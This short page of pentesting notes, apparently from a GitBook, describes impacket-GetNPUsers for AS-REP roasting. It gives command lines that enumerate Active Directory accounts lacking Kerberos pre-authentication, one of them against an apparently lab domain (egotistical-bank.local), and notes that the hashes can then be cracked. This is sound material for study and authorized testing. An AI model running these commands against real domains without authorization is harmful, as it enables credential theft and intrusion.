---
icon: ticket
description: AS-REP roasting with impacket-GetNPUsers against accounts without Kerberos pre-authentication.
layout:
  description:
    visible: false
---

# impacket-GetNPUsers - Tool

### impacket-GetNPUsers

> This tool, also from the **Impacket** suite, is used to enumerate Active Directory accounts configured to not require Kerberos pre-authentication. These accounts are vulnerable to an attack called **AS-REP Roasting**.

Example:

```bash
impacket-GetNPUsers domain.local/ -no-pass -usersfile users.txt
```

* This command lists valid users in the `egotistical-bank.local` domain and checks which accounts do not require pre-authentication. The results can then be used to attempt cracking the recovered hashes.

```bash
impacket-GetNPUsers egotistical-bank.local/ -no-pass -usersfile users.txt
```

<figure><img src="../../.gitbook/assets/image (1601).png" alt=""><figcaption></figcaption></figure>
